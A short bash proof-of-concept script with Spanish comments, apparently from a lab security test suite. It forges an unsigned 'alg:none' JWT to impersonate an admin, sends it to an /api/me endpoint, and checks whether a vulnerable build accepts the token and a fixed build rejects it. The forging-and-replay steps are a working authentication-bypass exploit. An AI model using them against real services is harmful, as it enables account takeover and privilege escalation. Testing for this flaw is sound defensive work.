#!/usr/bin/env bash
# V02 - JWT alg:none (CWE-345). Falsifica la sesion del admin r3.
POC_ID=V02; source "$(dirname "$0")/lib.sh"
TOK="$(forge_none_jwt r3 admin)"
RESP="$(curl -s "$BASE/api/me" -H "Authorization: Bearer $TOK")"
record "Token forjado alg:none" "$TOK"
record "GET /api/me con token forjado" "$RESP"
LEGIT="$(login_token "$BASE" dana@lab.local dana-password-123)"
ME="$(curl -s "$BASE/api/me" -H "Authorization: Bearer $LEGIT")"
record "GET /api/me con token legitimo" "$ME"
if [ "$TARGET" = vulnerable ]; then
  echo "$RESP" | grep -q '"role":"admin"' && pass "sesion de admin falsificada con alg:none" || fail "no se acepto el token forjado"
else
  echo "$RESP" | grep -q '"role":"admin"' && fail "el token forjado aun se acepta"
  echo "$ME" | grep -q '"sub":"r1"' && pass "alg:none rechazado y login legitimo OK" || fail "el login legitimo se rompio"
fi
